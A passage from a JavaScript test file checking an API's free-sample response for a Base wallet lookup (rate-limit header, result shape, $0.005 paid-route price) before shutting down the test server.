    assert.equal(free.headers.get("x-free-limit"), "3");
    const freeJson = await free.json();
    assert.equal(freeJson.freeSample, true);
    assert.equal(freeJson.result.check, "base-wallet");
    assert.equal(freeJson.result.address, addr.toLowerCase());
    assert.ok(freeJson.result.usdc && freeJson.result.sources, "free sample shape");
    assert.equal(freeJson.paidRoute.price, "$0.005");
    ok("v0.20 free hero sample labelled real snapshot + cap headers");
  } finally { srv.kill("SIGTERM"); }
}

console.log(`\nALL ${n} TESTS PASS — no payment sent, $0 spent.`);
